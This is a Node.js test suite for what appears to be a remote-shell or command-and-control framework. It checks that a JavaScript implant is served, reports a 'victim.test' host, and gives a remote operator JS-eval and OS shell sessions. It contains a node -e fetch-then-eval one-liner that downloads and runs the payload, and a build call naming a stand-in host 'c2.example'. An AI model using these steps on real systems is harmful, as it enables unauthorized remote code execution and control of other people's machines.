import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import vm from "node:vm";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { WebSocket } from "ws";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

function waitForServer(baseUrl, timeout = 10000) {
  const start = Date.now();
  return new Promise((resolve, reject) => {
    const tryFetch = async () => {
      try {
        const res = await fetch(`${baseUrl}/login`);
        if (res.status === 200) return resolve();
      } catch {}
      if (Date.now() - start > timeout) return reject(new Error("server did not start"));
      setTimeout(tryFetch, 100);
    };
    tryFetch();
  });
}

async function login(baseUrl, user, pass) {
  const res = await fetch(`${baseUrl}/login`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ username: user, password: pass }),
    redirect: "manual",
  });
  const cookie = res.headers.get("set-cookie") || "";
  const match = cookie.match(/rsl_session=([^;]+)/);
  if (!match) throw new Error("login did not set session cookie");
  return decodeURIComponent(match[1]);
}

async function apiGet(baseUrl, cookie, pathname) {
  const res = await fetch(`${baseUrl}${pathname}`, {
    headers: { cookie: `rsl_session=${encodeURIComponent(cookie)}` },
  });
  return res.json();
}

async function openShellWs(baseUrl, sessionId) {
  const wsUrl = baseUrl.replace(/^http/, "ws");
  const ws = new WebSocket(`${wsUrl}/api/ws/session/${sessionId}`, {
    headers: { "x-api-token": "apitok" },
  });
  await new Promise((resolve, reject) => {
    const timer = setTimeout(() => reject(new Error("ws open timeout")), 5000);
    ws.on("open", () => {
      clearTimeout(timer);
      resolve();
    });
    ws.on("error", reject);
  });
  return ws;
}

function waitForOutput(ws, predicate, timeoutMs = 4000) {
  return new Promise((resolve, reject) => {
    let text = "";
    let meta = null;
    const timer = setTimeout(() => {
      cleanup();
      reject(new Error(`timeout waiting for output, got: ${JSON.stringify(text.slice(-500))}`));
    }, timeoutMs);
    const onMsg = (data, isBinary) => {
      if (!isBinary) {
        const msg = JSON.parse(data.toString());
        if (msg.type === "meta") meta = msg.session;
      } else {
        text += data.toString("utf8");
      }
      if (predicate(text, meta)) {
        cleanup();
        resolve({ text, meta });
      }
    };
    const onClose = (code) => {
      cleanup();
      resolve({ text, closed: true, code });
    };
    const cleanup = () => {
      clearTimeout(timer);
      ws.off("message", onMsg);
      ws.off("close", onClose);
    };
    ws.on("message", onMsg);
    ws.on("close", onClose);
  });
}

async function waitFor(predicate, timeoutMs = 5000, label = "condition") {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const value = await predicate();
    if (value) return value;
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`timeout waiting for ${label}`);
}

function isPrompt(t) {
  return /js>\u001b\[0m $/.test(t) || /js> $/.test(t);
}

function isContinuation(t) {
  return /\.\.\.\s*(?:\u001b\[0m)?$/.test(t);
}

async function waitPrompt(ws) {
  return (await waitForOutput(ws, (t) => isPrompt(t), 5000)).text;
}

describe("jsh payload", () => {
  let server;
  let baseUrl;
  let wsBase;
  let cookie;
  let csrf;
  const cleanups = [];

  before(async () => {
    const port = 19500 + Math.floor(Math.random() * 400);
    baseUrl = `http://127.0.0.1:${port}`;
    wsBase = `ws://127.0.0.1:${port}`;
    server = spawn("node", ["server.js"], {
      cwd: root,
      env: {
        ...process.env,
        PORT: String(port),
        TCP_PORT: String(port + 1),
        TLS_PORT: String(port + 2),
        AUTH_USER: "admin",
        AUTH_PASS: "admin",
        AUTH_SECRET: "test-secret-for-deterministic-tokens",
        BUILD_TOKEN: "buildtok",
        PROXY_PORT: "0",
        API_TOKEN: "apitok",
        ENABLE_TCP: "false",
        ENABLE_TLS: "false",
        ENABLE_WEBSHELL: "false",
        ENABLE_MUX: "true",
      },
      stdio: "pipe",
    });
    server.stdout.on("data", () => {});
    server.stderr.on("data", () => {});
    await waitForServer(baseUrl, 15000);
    cookie = await login(baseUrl, "admin", "admin");
    const csrfRes = await apiGet(baseUrl, cookie, "/api/csrf");
    csrf = csrfRes.csrf;
  });

  after(async () => {
    for (const fn of cleanups) {
      try { await fn(); } catch {}
    }
    if (server) server.kill("SIGTERM");
  });

  it("serves /dl/jsh with token auth and optional raw mode", async () => {
    const noToken = await fetch(`${baseUrl}/dl/jsh`);
    assert.equal(noToken.status, 403);

    const res = await fetch(`${baseUrl}/dl/jsh?token=buildtok`);
    assert.equal(res.status, 200);
    assert.match(res.headers.get("content-type"), /application\/javascript/);
    const body = await res.text();
    assert.ok(body.startsWith(`globalThis.__RSL_CONFIG__ = {"server":"${wsBase}/mux","token":"buildtok"};`));
    assert.match(body, /\.rslShell\s*=/);

    const raw = await fetch(`${baseUrl}/dl/jsh?token=buildtok&raw=1`);
    const rawBody = await raw.text();
    assert.ok(!rawBody.includes("__RSL_CONFIG__ ="));
    if (body.length < rawBody.length) {
      assert.ok(body.length < 16000, `expected minified payload, got ${body.length} bytes`);
    }

    const dl = await fetch(`${baseUrl}/api/build/jsh?server=https://c2.example&tags=demo&reconnect=0`, {
      headers: { cookie: `rsl_session=${encodeURIComponent(cookie)}` },
    });
    assert.equal(dl.status, 200);
    assert.match(dl.headers.get("content-disposition"), /attachment; filename="rsl-jsh\.js"/);
    const dlBody = await dl.text();
    assert.ok(dlBody.startsWith(`globalThis.__RSL_CONFIG__ = {"server":"wss://c2.example/mux","token":"buildtok","tags":"demo","reconnect":false};`));
  });

  it("runs browser JS shell over mux with persistent context, multiline input, and reset", async () => {
    const rawSource = await (await fetch(`${baseUrl}/dl/jsh?token=buildtok&raw=1`)).text();
    const quietConsole = Object.fromEntries(["log", "info", "warn", "error", "debug"].map((k) => [k, () => {}]));
    const sandbox = vm.createContext({
      console: quietConsole,
      TextEncoder,
      TextDecoder,
      Uint8Array,
      ArrayBuffer,
      BigInt,
      Promise,
      WebSocket,
      document: {},
      location: { host: "victim.test" },
      navigator: { userAgent: "rsl-test" },
      setTimeout,
      clearTimeout,
    });
    const boot = `globalThis.__RSL_CONFIG__ = {"server":"${wsBase}/mux","token":"buildtok","autoConnect":false};\n${rawSource}\nglobalThis.__client = globalThis.rslShell({ reconnect: false });`;
    vm.runInContext(boot, sandbox);
    const client = sandbox.__client;
    cleanups.push(() => client.close());

    const host = await waitFor(async () => {
      const hosts = await apiGet(baseUrl, cookie, "/api/hosts");
      return hosts.find((h) => h.runtime === "browser" && h.hostname === "victim.test");
    }, 5000, "browser host");
    assert.equal(host.features & 8, 8);

    const autoSession = await waitFor(async () => {
      const sessions = await apiGet(baseUrl, cookie, "/api/sessions");
      return sessions.find((s) => s.transport === "mux" && s.kind === "js");
    }, 5000, "auto JS session");
    assert.equal(autoSession.alive, true);

    const ws = await openShellWs(baseUrl, autoSession.id);
    cleanups.push(() => ws.close());
    const banner = await waitForOutput(ws, (t, m) => Boolean(m) && isPrompt(t));
    assert.equal(banner.meta.kind, "js");

    ws.send(JSON.stringify({ type: "js_eval", code: "var answer = 40;" }));
    await waitPrompt(ws);

    ws.send(JSON.stringify({ type: "js_eval", code: "answer + 2" }));
    assert.match(await waitPrompt(ws), /42/);

    ws.send(JSON.stringify({ type: "js_eval", code: "console.log('hello', 123); 'done'" }));
    const logged = await waitPrompt(ws);
    assert.match(logged, /hello 123/);
    assert.match(logged, /done/);

    ws.send(JSON.stringify({ type: "js_eval", code: "function add(a, b) {" }));
    const partial1 = await waitForOutput(ws, (t) => isContinuation(t), 5000);
    assert.match(partial1.text, /\.\.\. /);
    ws.send(JSON.stringify({ type: "js_eval", code: "  return a + b;" }));
    await waitForOutput(ws, (t) => isContinuation(t), 5000);
    ws.send(JSON.stringify({ type: "js_eval", code: "}" }));
    await waitPrompt(ws);

    ws.send(JSON.stringify({ type: "js_eval", code: "add(answer, 2)" }));
    assert.match(await waitPrompt(ws), /42/);

    ws.send(JSON.stringify({ type: "js_eval", code: "await Promise.resolve(6 * 7)" }));
    assert.match(await waitPrompt(ws), /42/);

    ws.send(JSON.stringify({ type: "js_eval", code: "throw new Error('boom')" }));
    assert.match(await waitPrompt(ws), /boom/);

    ws.send(JSON.stringify({ type: "js_eval", code: "function unfinished(" }));
    await waitForOutput(ws, (t) => isContinuation(t), 5000);
    ws.send(JSON.stringify({ type: "js_eval", code: "", reset: true }));
    assert.match(await waitPrompt(ws), /context reset/);
    ws.send(JSON.stringify({ type: "js_eval", code: "answer" }));
    assert.match(await waitPrompt(ws), /40/);

    const badShell = await fetch(`${baseUrl}/api/hosts/${host.id}/shells`, {
      method: "POST",
      headers: {
        cookie: `rsl_session=${encodeURIComponent(cookie)}`,
        "x-csrf-token": csrf,
        "content-type": "application/json",
      },
      body: JSON.stringify({ command: "bash" }),
    });
    assert.equal(badShell.status, 400);
  });

  it("runs Node JS shell and OS shell channels over mux via node -e eval", async () => {
    const payloadUrl = `${baseUrl}/dl/jsh?token=buildtok&server=${encodeURIComponent(`${wsBase}/mux`)}&tags=node-test`;
    const child = spawn(process.execPath, ["-e", `fetch(${JSON.stringify(payloadUrl)}).then(r => r.text()).then(eval)`], {
      stdio: ["pipe", "pipe", "pipe"],
    });
    cleanups.push(() => child.kill("SIGKILL"));
    let stderr = "";
    child.stderr.on("data", (d) => { stderr += d.toString(); });

    const host = await waitFor(async () => {
      const hosts = await apiGet(baseUrl, cookie, "/api/hosts");
      return hosts.find((h) => h.runtime === "node" && (h.tags || "").includes("node-test"));
    }, 5000, "node host");
    assert.equal(host.features & 8, 8);

    const openChannel = async (command) => {
      const res = await fetch(`${baseUrl}/api/hosts/${host.id}/shells`, {
        method: "POST",
        headers: {
          cookie: `rsl_session=${encodeURIComponent(cookie)}`,
          "x-csrf-token": csrf,
          "content-type": "application/json",
        },
        body: JSON.stringify({ command }),
      });
      assert.equal(res.status, 200);
      const body = await res.json();
      const opened = await waitFor(async () => {
        const h = await apiGet(baseUrl, cookie, `/api/hosts/${host.id}`);
        return h.channelList.find((c) => c.channelId === body.channelId);
      }, 5000, `channel ${command}`);
      return { ...body, sessionId: opened.sessionId, kind: opened.kind };
    };

    const jsChannel = await openChannel("js");
    assert.equal(jsChannel.kind, "js");
    const jsWs = await openShellWs(baseUrl, jsChannel.sessionId);
    cleanups.push(() => jsWs.close());
    await waitPrompt(jsWs);

    jsWs.send(JSON.stringify({ type: "js_eval", code: "globalThis.n = 21" }));
    await waitPrompt(jsWs);
    jsWs.send(JSON.stringify({ type: "js_eval", code: "typeof process.platform === 'string' ? n * 2 : 0" }));
    assert.match(await waitPrompt(jsWs), /42/);
    jsWs.send(JSON.stringify({ type: "js_eval", code: "await new Promise(r => setTimeout(() => r(6 * 7), 20))" }));
    assert.match(await waitPrompt(jsWs), /42/);
    jsWs.send(JSON.stringify({ type: "js_eval", code: "const p = 99;" }));
    await waitPrompt(jsWs);
    jsWs.send(JSON.stringify({ type: "js_eval", code: "", reset: true }));
    await waitPrompt(jsWs);
    jsWs.send(JSON.stringify({ type: "js_eval", code: "p" }));
    const errOut = await waitPrompt(jsWs);
    assert.match(errOut, /p is not defined/);
    assert.doesNotMatch(errOut, /\x1b\[31mtrue\x1b\[0m/);
    assert.equal(stderr, "");

    const shChannel = await openChannel("sh");
    assert.equal(shChannel.kind, "pty");
    const shWs = await openShellWs(baseUrl, shChannel.sessionId);
    cleanups.push(() => shWs.close());
    await waitForOutput(shWs, () => false, 250).catch(() => {});
    shWs.send(Buffer.from("echo $((6 * 7))\n", "utf8"));
    const echoed = await waitForOutput(shWs, (t) => /(?:^|[\r\n])42\r?\n/.test(t), 5000);
    assert.match(echoed.text, /42/);
    assert.doesNotMatch(echoed.text, /stty rows/);

    shWs.send(JSON.stringify({ type: "resize", cols: 100, rows: 40 }));
    await new Promise((r) => setTimeout(r, 150));
    shWs.send(Buffer.from("stty size\n", "utf8"));
    const sized = await waitForOutput(shWs, (t) => /40 100/.test(t) || /Inappropriate ioctl/.test(t), 5000);
    assert.doesNotMatch(sized.text, /stty rows/);
    if (!/Inappropriate ioctl/.test(sized.text)) assert.match(sized.text, /40 100/);

    shWs.send(Buffer.from("exit\n", "utf8"));
    await waitFor(async () => {
      const s = await apiGet(baseUrl, cookie, `/api/sessions/${shChannel.sessionId}`);
      return s && s.alive === false;
    }, 5000, "shell exit");
  });
});
